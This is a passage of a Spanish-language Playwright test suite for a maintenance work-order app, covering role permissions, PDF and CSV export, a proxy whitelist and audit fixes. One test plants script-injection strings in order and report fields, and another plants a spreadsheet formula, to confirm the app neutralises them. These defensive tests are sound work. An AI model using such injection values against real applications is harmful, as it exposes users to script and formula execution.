        { FechaHora: 'FH1', HerramientaN: '8', Herramienta: 'Tijera', CantEsperada: '1', CantEncontrada: '0', Faltan: '1', Problema: 'Perdida' },
        { FechaHora: 'FH1', HerramientaN: '5', Herramienta: 'Cuchillo', CantEsperada: '2', CantEncontrada: '1', Faltan: '1', Problema: '' }];
      if (!document.getElementById('invh_historialWrap')) { const d = document.createElement('div'); d.id = 'invh_historialWrap'; document.body.appendChild(d); }
      renderHistorialInvh(); verInventarioInvh('FH1');
      const ov = document.querySelector('.invh-modal-ov'); const t = ov ? ov.innerText : '';
      out.inspeccion = !!ov && /Perdida/.test(t) && /Sin novedad reportada/.test(t) && /Estado/.test(t);
      if (ov) ov.remove();
      return out;
    });
    check('Inventario: botones Completa/Incompleta y faltantes', r.dosBotones && r.faltante && r.vuelveCompleto, r);
    check('Inventario (R-05): 20 categorías plegables y cerradas, sin armar las filas hasta abrir una; abrir otra cierra la anterior y lo marcado sigue con su cabecera "1 con novedad"; al guardar con algo por corregir se abre su categoría',
      r.inicio.grupos === 20 && r.inicio.abiertos === 0 && r.inicio.botones === 0 && r.inicio.elementos < 150
      && r.botonesTrasAbrir === r.n0 * 2 && r.otra.abiertos === '1' && r.otra.sigue === 1 && r.otra.cabecera === '1 con novedad' && r.otra.cabeceraOtra === ''
      && r.alGuardar.abierta && /indica cuántas faltan/.test(r.alGuardar.msg) && r.alGuardar.foco === 'invh_faltan_' + r.n, r);
    check('Ver inspección con columna Estado', r.inspeccion, r);
    await ctx.close();
  }

  // 8) Repuestos de la Hoja de Vida (sin Ubicación; con N° de parte, crítico, bodega y proveedor)
  {
    const { ctx, p } = await nuevaPagina(b);
    const r = await p.evaluate(() => {
      usuarioRol = 'admin';
      const host = document.createElement('div');
      host.innerHTML = `<table><tbody id="hvd_tbody_repuestos">${_htmlFilaRepuestoHVD({ codigo: 'C1', nombre: 'Filtro', cantidad: '2', ubicacion: 'B', observacion: 'o', numeroParte: 'P-9', critico: true, bodega: 'Comprar', proveedor: 'Prov' })}</tbody></table>`;
      document.body.appendChild(host);
      const leido = _leerRepuestosEditorHVD()[0];
      return { campos: [...host.querySelectorAll('[data-campo]')].map(e => e.dataset.campo).join(','), leido };
    });
    check('Repuestos HVD: código, repuesto, N° de parte, cantidad, crítico, bodega, proveedor y observación (sin Ubicación)',
      r.campos === 'codigo,nombre,numeroParte,cantidad,critico,bodega,proveedor,observacion' && r.leido.cantidad === '2' && r.leido.ubicacion === ''
      && r.leido.observacion === 'o' && r.leido.numeroParte === 'P-9' && r.leido.critico === true && r.leido.bodega === 'Comprar' && r.leido.proveedor === 'Prov', r);
    await ctx.close();
  }

  // 9) Permisos de la auditoría: lo que quedó solo para admin
  for (const rol of ['operario', 'admin']) {
    const { ctx, p } = await nuevaPagina(b, { '**/sheets/v4/**': r => r.fulfill({ status: 200, contentType: 'application/json', body: '{"values":[],"sheets":[],"valueRanges":[]}' }) });
    const r = await p.evaluate(async (rol) => {
      const out = { alerts: [] };
      window.alert = m => out.alerts.push(String(m)); window.confirmarAccion = async () => false; window.prompt = () => null;
      usuarioRol = rol; _aplicarRolUI(); googleAccessToken = 'SESS'; operacionAutenticada = true;
      sidebarGrupoExpandido.herramientas = true; renderSidebarOperaciones(); // "Reparar hoja" va en Herramientas
      const vis = el => !!el && getComputedStyle(el).display !== 'none';
      const menu = document.getElementById('sidebarOperaciones').innerText;
      out.menuNueva = /Nueva Orden/.test(menu); out.menuDash = /Dashboard/.test(menu);
      out.reparar = vis(document.querySelector('[data-onclick="repararHoja()"]'));
      const tabObs = document.getElementById('cronTabObservaciones'); tabObs.style.display = '';
      out.tabObs = vis(tabObs);
      _filtrarReportesPorFecha = l => l;
      allReportesSecadores = [{ Codigo: 'RS-1', Fecha: '2026-10-01', Hora: '6:00 a.m.', Secador: 'S', Tecnico: 'T' }];
      renderTablaReportesSecadores();
      out.borrarReporte = vis(document.querySelector('#rs_tablaWrap button[aria-label^="Eliminar"]'));
      out.cards = ['ie_codificacion', 'ieobs_codificacion', 'invs_codigo', 'prov_nombre'].map(id => vis(document.getElementById(id).closest('.card')));
      if (rol === 'operario') {
        const antes = out.alerts.length;
        for (const fn of [() => eliminarReporteSecador('RS-1'), () => eliminarEntregaTurno('X'), () => eliminarFechaRacha('2026-01-01'),
                          () => guardarObservacionOperario(), () => registrarInventarioEquipo(), () => agregarObservacionEquipo(),
                          () => invRegistrarServicio(), () => invRegistrarProveedor(), () => repararHoja()]) {
          try { await fn(); } catch (e) {}
        }
        out.bloqueos = out.alerts.slice(antes).filter(a => /Solo un administrador/.test(a)).length;
        cronMostrarSubTab('observaciones');
        out.obsAbierta = document.getElementById('cronSub-observaciones').classList.contains('active');
      }
      return out;
    }, rol);
    if (rol === 'operario') {
      check('Operario: el menú lateral no muestra Nueva Orden ni Dashboard', !r.menuNueva && !r.menuDash, r);
      check('Operario: no ve Reparar hoja, Observaciones, borrar reportes ni registrar equipos/servicios/proveedores',
        !r.reparar && !r.tabObs && !r.borrarReporte && r.cards.every(v => !v), r);
      check('Operario: las 9 acciones de admin se niegan aunque se llamen directo', r.bloqueos === 9 && !r.obsAbierta, r);
    } else {
      check('Admin: ve todo lo anterior', r.menuNueva && r.menuDash && r.reparar && r.tabObs && r.borrarReporte && r.cards.every(Boolean), r);
    }
    await ctx.close();
  }

  // 10) Órdenes: documento para imprimir/PDF, Exportar y reintento sin duplicar
  {
    const leidas = [];
    const { ctx, p } = await nuevaPagina(b, {
      '**/sheets/v4/**': route => {
        const u = decodeURIComponent(route.request().url());
        leidas.push(u);
        // Columna NumeroOrden: en Ordenes ya está OT-R1 (el intento anterior alcanzó a escribirla); en Tareas no.
        if (/values\/Ordenes!A:A/.test(u)) return route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ values: [['NumeroOrden'], ['OT-R1']] }) });
        return route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ values: [['NumeroOrden']] }) });
      },
    });
    const r = await p.evaluate(async () => {
      window.alert = () => {}; window.open = () => null;
      let doc = null; _entregarDocumentoImprimible = html => { doc = html; };
      allOrdenes = [
        { id: 'T1', NumeroOrden: 'OT-T1', Title: 'Cambio de filtros', Estado: 'Cerrada', TipoMantenimiento: 'Preventivo',
          tareas: [{ descripcion: 'Cambiar filtro de aire', ok: true, responsable: 'Ana', observacionFantasma: 'nota interna del equipo' }],
          repuestos: [{ codigo: 'R1', nombre: 'Filtro de aire', cantidad: 2, costoUnitario: 1000 }],
          servicios: [{ codigo: 'S1', nombre: 'Torno externo', cantidad: 1, costoUnitario: 5000 }] },
        { id: 'T2', NumeroOrden: 'OT-T2', Title: '=HYPERLINK("x")', Estado: 'Cerrada', TipoMantenimiento: 'Correctivo' },
        { id: 'T3', NumeroOrden: 'OT-T3', Title: 'Sigue abierta', Estado: 'En ejecución', TipoMantenimiento: 'Correctivo' },
      ];
      await descargarOrdenPDF('T1');
      const pdf = doc || '';
      // La sede va en el documento (Zipaquirá 1 y 2 tienen equipos con el mismo nombre)
      const sedeAntes = operacionActual; operacionActual = 'zipaquira2';
      doc = null; await descargarOrdenPDF('T1');
      const pdfZipa2 = doc || '';
      operacionActual = sedeAntes;
      doc = null; ordenDetalleId = 'T1'; imprimirOrden(); await new Promise(x => setTimeout(x, 200));
      const imprimir = doc || '';
      // Exportar: solo lo filtrado, y sin fórmulas ejecutables
      let blob = null; URL.createObjectURL = b => { blob = b; return 'blob:prueba'; };
      document.getElementById('filtroEstado').value = 'Cerrada';
      exportarExcel();
      const csv = blob ? await blob.text() : '';
      const opcionEnEjecucion = [...document.getElementById('filtroEstado').options].some(o => o.value === 'En ejecución');
      // Reintento de una orden en cola: Ordenes ya tenía la fila → solo se anexan las tareas
      const anexadas = []; window.asegurarHoja = async (n, cols) => cols; window.appendHoja = async (n) => { anexadas.push(n); };
      await guardarOrdenEnSheets({ NumeroOrden: 'OT-R1', tareas: [{ descripcion: 'x' }] }, { reintento: true });
      const enReintento = anexadas.splice(0);
      await guardarOrdenEnSheets({ NumeroOrden: 'OT-R2', tareas: [{ descripcion: 'x' }] });
      return { pdf, pdfZipa2, imprimir, csv, opcionEnEjecucion, enReintento, normal: anexadas };
    });
    check('PDF de la orden trae tareas, repuestos, servicios y totales', /Cambiar filtro de aire/.test(r.pdf) && /Filtro de aire/.test(r.pdf) && /Torno externo/.test(r.pdf) && /Total/.test(r.pdf));
    check('PDF de la orden dice de qué sede es (título del documento, encabezado y pie)',
      /<title>Orden OT-T1 — CO O-I ZIPAQUIRA 2<\/title>/.test(r.pdfZipa2) && /<div class="sub"><b>CO O-I ZIPAQUIRA 2<\/b> · Generada el/.test(r.pdfZipa2)
      && /OT-T1 · CO O-I ZIPAQUIRA 2 · Sistema de Órdenes de Trabajo/.test(r.pdfZipa2),
      (r.pdfZipa2.match(/<title>.*?<\/title>|<div class="sub">.*?Generada|<div class="footer">.*?<\/div>/g) || []).join(' | '));
    check('PDF de la orden no trae la observación interna', !/nota interna del equipo/.test(r.pdf));
    check('"Imprimir / PDF" del detalle abre el documento de la orden', /OT-T1/.test(r.imprimir) && /Cambiar filtro de aire/.test(r.imprimir));
    check('Exportar descarga CSV solo con lo filtrado', /OT-T1/.test(r.csv) && /OT-T2/.test(r.csv) && !/OT-T3/.test(r.csv), r.csv.slice(0, 200));
    check('Exportar no deja fórmulas ejecutables', r.csv.includes(`"'=HYPERLINK(""x"")"`), r.csv.slice(0, 300));
    check('Filtro de Lista incluye "En ejecución"', r.opcionEnEjecucion);
    check('Reintento sin señal no duplica la fila de la orden', JSON.stringify(r.enReintento) === JSON.stringify(['Tareas']), r.enReintento);
    check('Guardado normal no hace lecturas de más', JSON.stringify(r.normal) === JSON.stringify(['Ordenes', 'Tareas']) && !leidas.some(u => /OT-R2/.test(u)), r.normal);
    await ctx.close();
  }

  // 11) Dashboard sin la librería de gráficas, inventario por fecha, novedades y colores
  {
    const { ctx, p } = await nuevaPagina(b, { '**/sheets/v4/**': r => r.fulfill({ status: 200, contentType: 'application/json', body: '{"values":[],"sheets":[],"valueRanges":[]}' }) });
    const r = await p.evaluate(async () => {
      window.Chart = undefined;
      allOrdenes = [
        { NumeroOrden: 'A', Estado: 'Pendiente', TipoMantenimiento: 'Preventivo' },
        { NumeroOrden: 'B', Estado: 'En ejecución', TipoMantenimiento: 'Correctivo' },
        { NumeroOrden: 'C', Estado: 'Cerrada', TipoMantenimiento: 'Correctivo', servicios: [{ nombre: 'S', cantidad: 1, costoUnitario: 700 }] },
      ];
      let err = null; try { await cargarDashboard(); } catch (e) { err = e.message; }
      const kpi = id => document.getElementById(id).textContent;
      const movs = [['A', '2026-10-05', 'INGRESO', 10]];
      const fifo = { ok: _invConsumoSinLoteEnSuFecha(movs, 'A', '2026-10-06', 'SALIDA', 4), antes: _invConsumoSinLoteEnSuFecha(movs, 'A', '2026-10-01', 'SALIDA', 4) };
      // Novedades: abrir la sección ya no reescribe los encabezados
      const escrituras = []; window.sheetsRequest = async (m, r) => { escrituras.push(m + ' ' + r); return {}; };
      window.asegurarHoja = async (n, c) => c; window._leerHojaGenerica = async () => [];
      await cargarNovedadesDeSheets();
      const css = getComputedStyle(document.documentElement);
      return { err, total: kpi('kpi_total'), pend: kpi('kpi_pendientes'), serv: kpi('kpi_costo_serv'), fifo, escrituras, danger: css.getPropertyValue('--danger').trim() };
    });
    check('Dashboard sin Chart.js igual muestra los indicadores', !r.err && r.total === '3' && r.serv !== '—', r);
    check('Dashboard: "Pendientes" cuenta lo que está en ejecución, igual que Inicio', r.pend === '2', r.pend);
    check('Inventario: salida fechada antes de su ingreso se detecta', r.fifo.ok === 0 && r.fifo.antes === 4, r.fifo);
    check('Novedades no reescribe encabezados al abrir', r.escrituras.length === 0, r.escrituras);
    check('Color de error (--danger) definido', r.danger === '#c62828', r.danger);
    await ctx.close();
  }

  // 12) Fotos: un fallo del proxy lo pausa, pero no hasta recargar
  {
    let proxyCalls = 0, falla = true;
    const jpg = Buffer.from(JPG_B64, 'base64');
    const { ctx, p } = await nuevaPagina(b, {
      '**/foto?id=*': route => { proxyCalls++; return falla ? route.fulfill({ status: 503, body: '' }) : route.fulfill({ status: 200, contentType: 'image/jpeg', body: jpg }); },
      'https://script.google.com/macros/s/fake-apps/**': route => route.fulfill({ status: 200, contentType: 'application/json', body: JSON.stringify({ ok: true, mimeType: 'image/jpeg', base64: JPG_B64 }) }),
    });
    await p.evaluate(async () => { googleAccessToken = 'SESS.x'; window._fotosUrlSede = () => 'https://script.google.com/macros/s/fake-apps/exec'; await _obtenerDataUrlFoto('FOTOIDXXXXXXXXXXA1'); });
    const tras1 = proxyCalls;
    await p.evaluate(async () => { await _obtenerDataUrlFoto('FOTOIDXXXXXXXXXXA2'); });
    const enPausa = proxyCalls - tras1;
    falla = false;
    const r = await p.evaluate(async () => { _fotosProxyPausaHasta = Date.now() - 1; return (await _obtenerDataUrlFoto('FOTOIDXXXXXXXXXXA3')).startsWith('data:image'); });
    check('Fotos: tras un fallo, el proxy se pausa y luego se vuelve a usar', tras1 === 1 && enPausa === 0 && r && proxyCalls === 2, { tras1, enPausa, proxyCalls, r });
    await ctx.close();
  }

  // 13) Login legible en modo oscuro
  {
    const ctx = await b.newContext({ colorScheme: 'dark' });
    await ctx.addInitScript(() => { try { localStorage.setItem('tema', 'dark'); } catch (e) {} });
    const p = await ctx.newPage();
    await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(500);
    const r = await p.evaluate(() => {
      if (!document.getElementById('loginOverlay')) mostrarLoginOverlay();
      const lab = document.querySelector('#loginOverlay label');
      return { label: getComputedStyle(lab).color, placeholder: document.getElementById('loginDocumento').placeholder };
    });
    check('Login en oscuro: etiquetas con color claro y ejemplo ficticio', r.label === 'rgb(170, 177, 188)' && !/\d{6,}/.test(r.placeholder), r);
    await ctx.close();
  }

  // 14) Arranque con la sesión ya abierta (como al volver a abrir la app).
  //     La carga de la prueba 1 es sin sesión; con sesión se dibuja el menú
  //     lateral apenas arranca el script, y un error ahí detenía toda la app.
  for (const rol of ['operario', 'admin']) {
    const ctx = await b.newContext();
    await ctx.route('**/sheets/v4/**', r => r.fulfill({ status: 200, contentType: 'application/json', body: '{"values":[],"sheets":[],"valueRanges":[]}' }));
    await ctx.addInitScript((rol) => {
      sessionStorage.setItem('gUser', JSON.stringify({ name: 'Prueba', email: 'p@x', initials: 'PR' }));
      sessionStorage.setItem('gToken', 'SESS.x'); sessionStorage.setItem('gRol', rol);
      sessionStorage.setItem('operacionAutenticada', 'zipaquira');
      try { localStorage.setItem('operacionActual', 'zipaquira'); } catch (e) {}
    }, rol);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(1500);
    const r = await p.evaluate(() => ({ menu: document.getElementById('sidebarOperaciones').innerText, rol: usuarioRol }));
    const esperado = rol === 'admin' ? /Nueva Orden/.test(r.menu) : !/Nueva Orden/.test(r.menu);
    check(`Arranque con sesión abierta (${rol}): sin errores de JS y menú correcto`, errs.length === 0 && /Pendientes/.test(r.menu) && esperado && r.rol === rol, { errs: errs.slice(0, 2), rol: r.rol, menu: r.menu.slice(0, 300) });
    await ctx.close();
  }

  // 15) App + proxy real: todo lo que hace un operario pasa la lista blanca.
  //     Las peticiones al proxy van al código real del Worker (Google simulado):
  //     si una función nueva de la app usa una operación que el proxy no
  //     permite, esta prueba lo dice antes de publicar.
  {
    const crypto = require('crypto'); const os = require('os'); const { pathToFileURL } = require('url');
    const tmp = path.join(os.tmpdir(), `cf-proxy-app-${process.pid}.mjs`);
    fs.copyFileSync(path.join(RAIZ, 'proxy-seguridad', 'cloudflare-proxy.js'), tmp);
    const worker = (await import(pathToFileURL(tmp).href)).default; fs.unlinkSync(tmp);
    const h = p => crypto.createHash('sha256').update(p).digest('hex').toUpperCase();
    const { privateKey } = crypto.generateKeyPairSync('rsa', { modulusLength: 2048 });
    const env = { GOOGLE_SA_EMAIL: 'sa@x', GOOGLE_SA_PRIVATE_KEY: privateKey.export({ type: 'pkcs8', format: 'pem' }), SESSION_SECRET: 's', USUARIOS_SHEET_ID: 'HU' };
    const fetchOriginal = globalThis.fetch; let b1 = '';
    globalThis.fetch = async (url, init = {}) => {
      url = String(url); const m = init.method || 'GET'; const d = decodeURIComponent(url);
      if (url.includes('oauth2')) return new Response(JSON.stringify({ access_token: 'T', expires_in: 3600 }));
      if (url.includes('/HU/')) return new Response(JSON.stringify({ values: [['Documento', 'Nombre', 'PINHash', 'Rol', 'Activo'], ['111', 'Op', h('482915'), 'operario', 'SI']] }));
      if (url.includes('fields=')) return new Response(JSON.stringify({ sheets: ['Ordenes', 'Tareas', 'Config', 'HorasEquipos', 'Movimientos'].map((t, i) => ({ properties: { sheetId: i, title: t } })) }));
      if (d.includes('Config!A1:A1')) return new Response(JSON.stringify({ values: [[h('clave-sede').toLowerCase()]] }));
      if (d.includes('Config!B1')) { if (m === 'PUT') { b1 = JSON.parse(init.body).values[0][0]; return new Response('{}'); } return new Response(JSON.stringify({ values: b1 ? [[b1]] : [] })); }
      if (url.includes('values:batchGet')) { const n = (url.match(/ranges=/g) || []).length; return new Response(JSON.stringify({ valueRanges: Array.from({ length: n }, () => ({ values: [] })) })); }
      return new Response(JSON.stringify(m === 'GET' ? { values: [] } : { replies: [{}], updates: {} }), { headers: { 'Content-Type': 'application/json' } });
    };
    const ses = (await (await worker.fetch(new Request('https://w/login', { method: 'POST', body: JSON.stringify({ documento: '111', pin: '482915' }) }), env)).json()).session;
    // La clave de la sede da el pase de sede que la app manda en cada petición.
    const INV_ZIPA = '1cqfk7gKRX4MfnHnPEZy7WGOunwT7kYLfJ14_W10Wh3s', ORD_SOACHA = '1Dv4veJWQPP2tZkYXRXLPo0MQmu8cR843TBO3D0uChP8';
    const paseSede = (await (await worker.fetch(new Request('https://w/sede', { method: 'POST', headers: { Authorization: 'Bearer ' + ses },
      body: JSON.stringify({ spreadsheetId: INV_ZIPA, clave: 'clave-sede' }) }), env)).json()).paseSede;
    const rechazos = [];
    const ctx = await b.newContext({ serviceWorkers: 'block' });
    await ctx.route('**/*.workers.dev/**', async route => {
      const rq = route.request();
      const resp = await worker.fetch(new Request(rq.url(), { method: rq.method(), headers: rq.headers(), body: ['GET', 'HEAD'].includes(rq.method()) ? undefined : rq.postData() }), env);
      const txt = await resp.text();
      if (resp.status === 403) rechazos.push(rq.method() + ' ' + decodeURIComponent(rq.url().replace(/^.*workers\.dev/, '')).slice(0, 120));
      return route.fulfill({ status: resp.status, body: txt, headers: { 'Content-Type': 'application/json' } });
    });
    await ctx.addInitScript(({ ses, paseSede }) => {
      sessionStorage.setItem('gUser', JSON.stringify({ name: 'Op', email: '111', initials: 'OP' }));
      sessionStorage.setItem('gToken', ses); sessionStorage.setItem('gRol', 'operario');
      sessionStorage.setItem('operacionAutenticada', 'zipaquira'); try { localStorage.setItem('operacionActual', 'zipaquira'); } catch (e) {}
      sessionStorage.setItem('paseSede', JSON.stringify({ sede: 'zipaquira', pase: paseSede }));
    }, { ses, paseSede });
    const p = await ctx.newPage(); const errs = []; p.on('pageerror', e => errs.push(String(e)));
    p.on('dialog', d => d.dismiss().catch(() => {}));
    await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(2500);
    const r = await p.evaluate(async () => {
      const fallos = [];
      const pasos = [
        () => showPanel('pendientes'), () => showPanel('novedades'), () => showPanel('cronograma'),
        () => cronMostrarSubTab('compresores'), () => cronMostrarSubTab('herramienta'),
        () => abrirInventario('zipaquira'), () => invMostrarSubTab('stock'), () => invMostrarSubTab('movimiento'),
        () => abrirPlanMantenimiento('zipaquira'), () => pmMostrarSubTab('horas'),
        () => appendHoja(SH.cronogramaRegistros, [['2026-10-11', 'T1', 'A1', 'SI']]),
        () => _actualizarFilasPorClaveEnLote(SH.horasEquipos, HORAS_EQUIPOS_COLS, 'Equipo', { CA1: { HorasActuales: '100' } }),
        () => crearHojaSiNoExiste('HojaNuevaPrueba'),
        () => eliminarFilasDondeCumple(SH.tareas, f => f.NumeroOrden === 'OT-X'),
        async () => { const t = await _invAdquirirLock(_invSpreadsheetId('zipaquira')); await _invLiberarLock(_invSpreadsheetId('zipaquira'), t); },
        () => _origenesInformeEnSheets(),
        () => guardarOrdenEnSheets({ NumeroOrden: 'OT-P1', Title: 'x', tareas: [{ descripcion: 'y' }] }, { reintento: true }),
        // Empalme de entrega: lo que llena el operario en planta.
        () => _actualizarFilaPorClave(SH.empalmeRecepcion, EMPALME_RECEPCION_COLS, 'Equipo', 'JOY 2', { Estado: 'Operativo' }),
        () => appendHoja(SH.empalmeHallazgos, [['H-1', 'JOY 2', 'Fuga', 'Alta', 'Abierto', '', 'Op', '2026-10-14']]),
        () => appendHoja(SH.empalmeFotos, [['JOY 2', 'F1', '', 'Op', '2026-10-14']]),
        () => _actualizarFilasPorClaveEnLote(SH.empalmeEvaluacion, EMPALME_EVALUACION_COLS, 'Clave', { 'JOY 2|aceite': { Equipo: 'JOY 2', Item: 'aceite', Estado: 'Bueno' } }),
        // El operario abre la ficha: la pestaña de mantenimientos anteriores se crea y se lee.
        () => asegurarHoja(SH.empalmeMantenimientos, EMPALME_MANTENIMIENTOS_COLS), () => leerHojaGenerica(SH.empalmeMantenimientos),
      ];
      for (const paso of pasos) { try { await paso(); } catch (e) { fallos.push(String(e.message).slice(0, 120)); } await new Promise(x => setTimeout(x, 250)); }
      // Con la clave de Zipaquirá, las hojas de otra sede siguen cerradas (y eso no vuelve a pedir la clave de Zipaquirá).
      const otra = await fetch(SHEETS_API + '/v4/spreadsheets/' + OPERACIONES.soacha.spreadsheetId + '/values/' + encodeURIComponent('Ordenes!A1:B2'),
        { headers: { Authorization: 'Bearer ' + googleAccessToken } });
      const otraSede = otra.status + ':' + ((await otra.json()).sede === true);
      await new Promise(x => setTimeout(x, 300));
      const sigueEnZipa = operacionAutenticada === true && !document.getElementById('claveSedeInput');
      const sedeOk = await validarClaveSedeDirecto('zipaquira', 'clave-sede');
      const paseGuardado = !!JSON.parse(sessionStorage.getItem('paseSede') || '{}').pase;
      const sedeMal = await validarClaveSedeDirecto('zipaquira', 'otra');
      return { fallos, sedeOk, sedeMal, otraSede, sigueEnZipa, paseGuardado };
    });
    globalThis.fetch = fetchOriginal;
    const rechazosZipa = rechazos.filter(x => !x.includes(ORD_SOACHA));
    check('App + proxy real: el operario no choca con la lista blanca (con el pase de su sede en cada petición)', rechazosZipa.length === 0 && r.fallos.length === 0 && errs.length === 0, { rechazos: rechazosZipa, fallos: r.fallos, errs: errs.slice(0, 2) });
    check('App + proxy real: con la clave de Zipaquirá no se abren las hojas de otra sede, y eso no vuelve a pedir la clave de Zipaquirá',
      r.otraSede === '403:true' && r.sigueEnZipa, r);
    check('Clave de sede se valida en el proxy (correcta sí, incorrecta no) y la correcta deja guardado el pase de sede', r.sedeOk === true && r.sedeMal === false && r.paseGuardado, r);
    await ctx.close();
  }

  // 16) Altos de la auditoría en la app
  {
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': r => r.fulfill({ status: 200, contentType: 'application/json', body: '{"values":[],"sheets":[],"valueRanges":[]}' }) });
    const r = await p.evaluate(async () => {
      const out = {};
      window.alert = m => { (out.alerts = out.alerts || []).push(String(m)); };
      window.confirmarAccion = async () => true;
      // A2: firma y comilla simple no se ejecutan
      window.__xss = 0;
      allOrdenes = [{ id: 'X1', NumeroOrden: 'OT-X1', Estado: 'Pendiente', FirmaCreador: 'x" onerror="window.__xss=1' }];
      await verDetalle('X1'); await new Promise(x => setTimeout(x, 300));
      _filtrarReportesPorFecha = l => l; window.verReporteSecador = () => {};
      allReportesSecadores = [{ Codigo: "A');window.__xss=2;//", Fecha: '2026-10-01', Hora: '6:00 a.m.', Secador: 'S', Tecnico: 'T' }];
      renderTablaReportesSecadores();
      document.querySelector('#rs_tablaWrap button')?.click();
      out.xss = window.__xss;
      out.esc0 = esc(0) + '|' + esc(null) + '|' + esc("a'b");
      // A7: stock sumado por producto
      window.obtenerStockInventarioDirecto = async () => [{ codigo: 'R1', nombre: 'Filtro', cantidad: 5 }];
      out.faltantes = await verificarStockSuficiente({ repuestos: [{ codigo: 'R1', cantidad: 3 }], insumos: [{ nombre: 'filtro', cantidad: 3 }] });
      // A4 + A7: marcar realizada sin stock no cierra; si Google falla, no descuenta y vuelve a como estaba
      let descontado = 0; window.descontarInventarioPorCierreOrden = async () => { descontado++; return { descontados: [], noEncontrados: [], errores: [] }; };
      googleAccessToken = 'SESS';
      allOrdenes = [{ id: 'C1', NumeroOrden: 'OT-C1', Estado: 'Pendiente', repuestos: [{ codigo: 'R1', cantidad: 9 }] }];
      await marcarRealizada('C1');
      out.sinStock = allOrdenes[0].Estado;
      allOrdenes = [{ id: 'C2', NumeroOrden: 'OT-C2', Estado: 'Pendiente', repuestos: [{ codigo: 'R1', cantidad: 1 }] }];
      window.actualizarOrdenEnSheets = async () => { throw new Error('HTTP 503'); };
      await marcarRealizada('C2');
      out.falloGoogle = { estado: allOrdenes[0].Estado, descontado, aviso: (out.alerts || []).some(a => /No se pudo marcar como realizada/.test(a)) };
      // A6: una orden borrada en otro equipo no vuelve; las que nunca subieron, sí
      localStorage.setItem(LS_KEY, JSON.stringify([
        { NumeroOrden: 'A', Estado: 'Pendiente', _enSheets: true }, { NumeroOrden: 'B', Estado: 'Pendiente', _enSheets: true },
        { NumeroOrden: 'C', Estado: 'Pendiente' }, { NumeroOrden: 'D', Estado: 'Pendiente', _pendienteSync: true, _enSheets: true }]));
      window.cargarOrdenesDeSheets = async () => [{ NumeroOrden: 'A', Estado: 'Pendiente' }];
      window.detectarNombreHoja = async () => {};
      await cargarOrdenes();
      out.merge = allOrdenes.map(o => o.NumeroOrden).sort().join(',');
      // A3: descuentos pendientes
      operacionActual = 'zipaquira'; inventarioOperacionActual = 'zipaquira';
      window.obtenerStockInventarioDirecto = async () => [{ codigo: 'R1', nombre: 'Filtro', cantidad: 10 }];
      window._invGet = async () => [['R1', '2026-10-01', 'SALIDA', 1, 'u', 't', 'OT-1']];
      const hoy = _isoLocal(new Date());
      allOrdenes = [
        { NumeroOrden: 'OT-1', Estado: 'Cerrada', FechaCierre: hoy, repuestos: [{ codigo: 'R1', cantidad: 3 }] },
        { NumeroOrden: 'OT-2', Estado: 'Cerrada', FechaCierre: hoy, insumos: [{ nombre: 'filtro', cantidad: 1 }] },
        { NumeroOrden: 'OT-3', Estado: 'Pendiente', repuestos: [{ codigo: 'R1', cantidad: 4 }] },
        { NumeroOrden: 'OT-4', Estado: 'Cerrada', FechaCierre: '2020-01-01', repuestos: [{ codigo: 'R1', cantidad: 4 }] },
      ];
      out.pendientes = (await _calcularDescuentosPendientes('2026-01-01')).map(p => p.numeroOrden + ':' + p.faltante).join(',');
      // A5: la clave de sede se escribe en un campo de contraseña
      const promesa = _pedirClaveSede('Zipaquirá');
      const campo = document.getElementById('claveSedeInput');
      out.tipoCampo = campo && campo.type;
      campo.value = 'secreta'; campo.closest('form').requestSubmit();
      out.clave = await promesa;
      return out;
    });
    check('A2: firma ni comilla simple en botones ejecutan código', r.xss === 0, r.xss);
    check('A2: esc() escapa comilla simple y muestra el 0', r.esc0 === "0||a&#39;b", r.esc0);
    check('A7: stock sumado por producto (3 + 3 > 5)', r.faltantes.length === 1 && r.faltantes[0].pedido === 6, r.faltantes);
    check('A7: "Marcar realizada" no cierra sin stock', r.sinStock === 'Pendiente', r.sinStock);
    check('A4: si Google no recibe el cierre, la orden vuelve a como estaba y no se descuenta inventario', r.falloGoogle.estado === 'Pendiente' && r.falloGoogle.descontado === 0 && r.falloGoogle.aviso, r.falloGoogle);
    check('A6: la orden borrada en otro equipo no reaparece (y las que no han subido, sí)', r.merge === 'A,C,D', r.merge);
    check('A3: descuentos pendientes por orden cerrada', r.pendientes === 'OT-1:2,OT-2:1', r.pendientes);
    check('A5: clave de sede en campo de contraseña', r.tipoCampo === 'password' && r.clave === 'secreta', r);
    check('Altos: sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }

  // Editar los repuestos de una orden YA cerrada ajusta el inventario por la
  // diferencia (antes guardaba la cantidad nueva y el inventario se quedaba
  // con la vieja: 4 en la orden, 3 descontados), contra un Sheets en memoria.
  {
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const invId = await p.evaluate(() => _invSpreadsheetId('zipaquira'));
    fake.crear(invId, 'Productos', [['Codigo', 'Nombre', 'Unidad'], ['FIL', 'Filtro de aire', 'und']]);
    fake.crear(invId, 'Movimientos', [['Codigo', 'Fecha', 'Tipo', 'Cantidad', 'Usuario', 'Timestamp', 'Responsable', 'Equipo', 'Obs', 'Stock', 'Precio'],
      ['FIL', '2026-09-01', 'INGRESO', '10', 'u', 't', '', '', '', '10', '1000'],
      ['FIL', '2026-09-02', 'SALIDA', '3', 'u', 't', 'OT-E', 'CB1', 'Salida automática por cierre de orden de trabajo', '7', '']]);
    fake.crear(invId, 'Config', [['clave'], ['']]);
    const r = await p.evaluate(async () => {
      window.alert = () => {};
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionActual = 'zipaquira'; operacionAutenticada = true;
      currentUser = { name: 'Ana Prueba', email: 'ana@x' };
      window.actualizarOrdenEnSheets = async () => {}; // la orden en sí se guarda bien; aquí interesa el inventario
      const stock = async () => (await obtenerStockInventarioDirecto('zipaquira')).find(x => x.codigo === 'FIL')?.cantidad;
      const cantidad = v => { document.querySelectorAll('#e_tbody_repuestos tr')[0].querySelectorAll('input,select')[2].value = v; };
      const editar = async (id, cambiar) => { abrirModalCompletar(id); cambiar(); await guardarEdicion(); };
